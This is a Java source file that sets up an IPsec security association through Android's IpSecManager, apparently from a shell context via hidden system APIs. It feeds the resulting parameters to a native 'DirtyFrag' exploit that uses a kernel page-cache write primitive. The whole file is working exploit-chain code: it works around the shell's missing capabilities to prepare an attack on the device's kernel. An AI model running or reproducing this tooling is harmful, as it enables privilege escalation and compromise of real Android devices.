/*
 * IpsecBridge.java - minimal, self-contained replacement for the DirtyFrag
 * Android app's IPsec setup step.
 *
 * Why: the shell domain has CapEff=0 and cannot open NETLINK_XFRM, so the
 * IPsec ESP/UDP-encap SA required by the DirtyFrag page-cache write primitive
 * must be created through the platform IpSecManager binder API (system_server
 * holds CAP_NET_ADMIN). The original DirtyFrag app does exactly this. Instead
 * of shipping that whole app, we ship this tiny class and run it with
 * `app_process`, which then exec()s the native exploit with the SA parameters.
 *
 * Equivalent to ExploitRunner.java's runExploit() IPsec block.
 */
package com.dco;

import android.content.Context;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager.UdpEncapsulationSocket;
import android.net.IpSecManager.SecurityParameterIndex;

import java.io.File;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.security.SecureRandom;

public final class IpsecBridge {
    private static String hex(byte[] b) {
        StringBuilder s = new StringBuilder(b.length * 2);
        for (byte x : b) s.append(String.format("%02x", x & 0xff));
        return s.toString();
    }

    public static void main(String[] args) throws Exception {
        // args: <native-binary> [native args...]
        if (args.length < 1) {
            System.err.println("usage: app_process ... com.dco.IpsecBridge <binary> [args...]");
            System.exit(2);
        }
        // ActivityThread/AppGlobals are hidden APIs. Under app_process there
        // is no Application object, so bring up a system ActivityThread and
        // take its Context (has a real package manager + system services).
        Context ctx = null;
        try {
            Class<?> at = Class.forName("android.app.ActivityThread");
            Object thread = at.getMethod("systemMain").invoke(null);
            ctx = (Context) at.getMethod("getSystemContext").invoke(thread);
        } catch (Throwable t) {
            System.err.println("[ipsec-bridge] systemMain ctx failed: " + t);
        }
        if (ctx == null) {
            try {
                Class<?> at = Class.forName("android.app.ActivityThread");
                ctx = (Context) at.getMethod("currentApplication").invoke(null);
            } catch (Throwable ignored) {}
        }
        if (ctx == null) throw new IllegalStateException("no application context");

        IpSecManager ipsec = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");

        InetAddress loopback = InetAddress.getByName("127.0.0.1");
        UdpEncapsulationSocket encapSock = ipsec.openUdpEncapsulationSocket();
        SecurityParameterIndex spiObj = ipsec.allocateSecurityParameterIndex(loopback);
        byte[] aesKey = new byte[32];
        new SecureRandom().nextBytes(aesKey);

        DatagramSocket sender = new DatagramSocket();
        int senderPort = sender.getLocalPort();
        sender.close();

        IpSecTransform transform = new IpSecTransform.Builder(ctx)
                .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                .setIpv4Encapsulation(encapSock, senderPort)
                .buildTransportModeTransform(loopback, spiObj);

        int spi = spiObj.getSpi();
        int encapPort = encapSock.getPort();
        System.err.println("[ipsec-bridge] SPI=0x" + Integer.toHexString(spi)
                + " encap=" + encapPort + " sender=" + senderPort);

        // Two modes:
        //  (A) args[0] == "--serve <params> <done>": write SA params to a file,
        //      then block until <done> appears (or timeout). This keeps the
        //      IpSecTransform alive while a separate shell runs the native
        //      exploit with those params. Preferred: avoids execve under the
        //      app_process shell domain, which gets killed on this ROM.
        //  (B) otherwise: exec args as a command directly (legacy).
        if ("--serve".equals(args[0]) && args.length >= 3) {
            String paramsFile = args[1];
            String doneFile = args[2];
            String params = "--encap-port " + encapPort
                    + " --sender-port " + senderPort
                    + " --spi " + Integer.toUnsignedString(spi)
                    + " --aes-key " + hex(aesKey) + "\n";
            try (java.io.FileWriter w = new java.io.FileWriter(paramsFile, false)) {
                w.write(params);
            }
            System.err.println("[ipsec-bridge] params written to " + paramsFile
                    + "; waiting for " + doneFile);
            File done = new File(doneFile);
            long deadline = System.currentTimeMillis() + 240000L;
            while (!done.exists() && System.currentTimeMillis() < deadline) {
                try { Thread.sleep(300); } catch (InterruptedException ie) { break; }
            }
            // Keep transform alive until here; now tear down.
            transform.close(); spiObj.close(); encapSock.close();
            System.exit(0);
        }

        String[] cmd = new String[args.length + 9];
        cmd[0] = args[0];
        cmd[1] = "--encap-port"; cmd[2] = String.valueOf(encapPort);
        cmd[3] = "--sender-port"; cmd[4] = String.valueOf(senderPort);
        cmd[5] = "--spi"; cmd[6] = Integer.toUnsignedString(spi);
        cmd[7] = "--aes-key"; cmd[8] = hex(aesKey);
        for (int i = 1; i < args.length; i++) cmd[8 + i] = args[i];

        int rc = -1;
        try {
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            pb.inheritIO();
            Process p = pb.start();
            rc = p.waitFor();
        } finally {
            transform.close();
            spiObj.close();
            encapSock.close();
        }
        System.exit(rc);
    }
}
